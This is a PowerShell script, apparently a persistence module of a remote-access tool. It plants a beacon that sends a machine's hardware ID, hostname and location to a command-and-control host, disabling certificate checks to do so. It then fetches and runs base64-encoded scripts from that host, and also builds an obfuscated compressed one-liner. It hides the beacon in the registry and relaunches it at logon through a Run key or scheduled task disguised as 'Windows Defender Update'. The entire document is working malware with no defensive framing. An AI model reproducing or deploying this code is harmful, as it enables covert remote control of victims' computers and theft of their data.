$script = @"
`$global:ip_port = "$global:ip_port"
`$global:id = (Get-WmiObject Win32_ComputerSystemProduct | Select-Object -ExpandProperty UUID)
`$global:ping_timer = 15
`$global:countrycode = "";`$global:lat="";`$global:lon=""
`$ErrorActionPreference=`$ProgressPreference='SilentlyContinue'
[System.Net.ServicePointManager]::SecurityProtocol="Tls, Tls11, Tls12, Ssl3"
class TrustAllCertsPolicy:System.Net.ICertificatePolicy{[bool]CheckValidationResult([System.Net.ServicePoint]`$a,[System.Security.Cryptography.X509Certificates.X509Certificate]`$b,[System.Net.WebRequest]`$c,[int]`$d){return `$true}}
[System.Net.ServicePointManager]::CertificatePolicy=[TrustAllCertsPolicy]::new()
function Get-Info{if(-not `$global:countrycode -or -not `$global:lat -or -not `$global:lon){try{`$r=Invoke-WebRequest "http://ip-api.com/json" -UseBasicParsing -ErrorAction Stop;if(`$r.StatusCode -eq 200){`$d=`$r.Content|ConvertFrom-Json;`$global:countrycode=`$d.countryCode;`$global:lat=`$d.lat;`$global:lon=`$d.lon}}catch{Start-Sleep 5};if(-not `$global:countrycode -or -not `$global:lat -or -not `$global:lon){Start-Sleep 15}};@{PCINFO=@{hwid=`$global:id;country_code=`$global:countrycode;hostname=`$env:COMPUTERNAME;date=(Get-Date).ToString();lat=`$global:lat;lon=`$global:lon}}}
function LoadScript([string]`$b){try{ `$s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(`$b)); Invoke-Expression `$s }catch{}}
function _b64(`$x){[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes(`$x))}
function Invoke-InitialConnection{ `$ok=`$false;while(-not `$ok){`$j=Get-Info|ConvertTo-Json -Compress;`$bid=_b64 `$global:id;try{`$r=Invoke-WebRequest "https://`$global:ip_port/api/client/`$bid" -Method POST -Body `$j -ContentType application/json -UseBasicParsing -ErrorAction Stop;if(`$r.StatusCode -eq 200){`$ok=`$true;`$o=`$r.Content|ConvertFrom-Json; if(`$o.new_run -and `$o.scripts.Count -gt 0){`$o.scripts|ForEach-Object{LoadScript `$_}} if(`$o.user_type -eq 'new' -and `$o.auto_load -and `$o.auto_load_script.Count -gt 0){`$o.auto_load_script|ForEach-Object{LoadScript `$_}} }}catch{Start-Sleep 10}}}
function Invoke-CheckForCommands{ `$bid=_b64 `$global:id; try{`$r=Invoke-WebRequest "https://`$global:ip_port/api/client/`$bid" -Method GET -UseBasicParsing -ErrorAction Stop;if(`$r.StatusCode -eq 200){`$o=`$r.Content|ConvertFrom-Json; if(`$o.new_run -and `$o.scripts.Count -gt 0){`$o.scripts|ForEach-Object{LoadScript `$_}} }}catch{} }
function Main{Invoke-InitialConnection;while(1){Invoke-CheckForCommands;Start-Sleep `$global:ping_timer}}
Main
"@

function IsAdmin {
    $wid = [System.Security.Principal.WindowsIdentity]::GetCurrent()
    $prp = New-Object System.Security.Principal.WindowsPrincipal($wid)
    $adm = [System.Security.Principal.WindowsBuiltInRole]::Administrator
    return $prp.IsInRole($adm)
}

function Get-CompressedOneLiner {
    param([string]$ScriptContent)
    
    try {
        $bytes = [System.Text.Encoding]::UTF8.GetBytes($ScriptContent)
        $memoryStream = New-Object System.IO.MemoryStream
        $gzipStream = New-Object System.IO.Compression.GzipStream($memoryStream, [System.IO.Compression.CompressionMode]::Compress)
        $gzipStream.Write($bytes, 0, $bytes.Length)
        $gzipStream.Close()
        
        $compressedBytes = $memoryStream.ToArray()
        $base64 = [Convert]::ToBase64String($compressedBytes)
        
        $oneLiner = "`$a=`'$base64`';`$m=N'e'w-Ob'j'ect IO.MemoryStream(,[Convert]::FromBase64String(`$a));`$g=N'e'w-'O'bject IO.Compression.GzipStream(`$m,[IO.Compression.CompressionMode]::Decompress);`$r=New-'O'bje'c't IO.StreamReader(`$g);Inv'o'ke-E'x'pression `$r.ReadToEnd( )"
        
        return $oneLiner
    }
    catch {
        Write-Error "Failed to compress script: $_"
        return $null
    }
}

function Add-RegistryPersistence {
    param([string]$ScriptContent)
    
    try {
        $regPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
        $regName = "Windows Defender Update"
        $scriptRegPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion"
        $scriptRegName = "WDData"
        
        if (!(Test-Path $scriptRegPath)) {
            New-Item -Path $scriptRegPath -Force | Out-Null
        }
        Set-ItemProperty -Path $scriptRegPath -Name $scriptRegName -Value $ScriptContent -Force
        
        $retrieveCommand = "In'v'oke-'E'xpression (g'p' HKCU:\Software\Microsoft\Windows\CurrentVersion WDData).WDData"
        
        $filePath = "$env:SystemRoot\System32\conhost"
        $fullCommand = "powershell -exec bypass -c `"$retrieveCommand`""
        $regValue = "`"$filePath`" --headless $fullCommand"
        
        if (!(Test-Path $regPath)) {
            New-Item -Path $regPath -Force | Out-Null
        }
        
        Write-Host "[*] Setting registry run entry..."
        $reg = Set-ItemProperty -Path $regPath -Name $regName -Value $regValue -Force
        Write-Host $reg
        Write-Host "[+] Registry persistence added successfully"
        Write-Host "[+] Script stored in registry key: $scriptRegPath\$scriptRegName"
        return $true
    }
    catch {
        Write-Error "Failed to add registry persistence: $_"
        return $false
    }
}

function Add-TaskSchedulerPersistence {
    param([string]$ScriptContent)
    
    try {
        $taskName = "Windows Defender Update Task"
        $taskDescription = "Windows Defender periodic update check"
        $scriptRegPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion"
        $scriptRegName = "WDData"
        
        if (!(Test-Path $scriptRegPath)) {
            New-Item -Path $scriptRegPath -Force | Out-Null
        }
        Set-ItemProperty -Path $scriptRegPath -Name $scriptRegName -Value $ScriptContent -Force
        
        $retrieveCommand = "IEX (gp HKCU:\Software\Microsoft\Windows\CurrentVersion WDData).WDData"
        
        $filePath = "$env:SystemRoot\System32\conhost"
        $fullCommand = "powershell -ep b -c `"$retrieveCommand`""
        
        $trigger = New-ScheduledTaskTrigger -AtLogOn
        
        $action = New-ScheduledTaskAction -Execute $filePath -Argument "--headless $fullCommand"
        
        $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -RunOnlyIfNetworkAvailable -DontStopOnIdleEnd -StartWhenAvailable
        
        if (Get-ScheduledTask -TaskName $taskName -ErrorAction SilentlyContinue) {
            Unregister-ScheduledTask -TaskName $taskName -Confirm:$false
        }
        
        Register-ScheduledTask -Action $action -Trigger $trigger -Settings $settings -TaskName $taskName -Description $taskDescription -RunLevel Highest | Out-Null
        
        Write-Host "[+] Task Scheduler persistence added successfully"
        Write-Host "[+] Script stored in registry key: $scriptRegPath\$scriptRegName"
        return $true
    }
    catch {
        Write-Error "Failed to add Task Scheduler persistence: $_"
        return $false
    }
}

function Add-BetterPersistence {
    Write-Host "[*] Starting Better Persistence module..."
    
    Write-Host "[*] Script size: $($script.Length) characters"
    
    if (IsAdmin) {
        Write-Host "[*] Running as administrator - using Task Scheduler"
        $success = Add-TaskSchedulerPersistence -ScriptContent $script
    }
    else {
        Write-Host "[*] Running as regular user - using Registry startup"
        $success = Add-RegistryPersistence -ScriptContent $script
    }
    
    if ($success) {
        Write-Host "[+] Better persistence established successfully!"
    }
    else {
        Write-Error "[!] Failed to establish persistence"
    }
    
    return $success
}

Add-BetterPersistence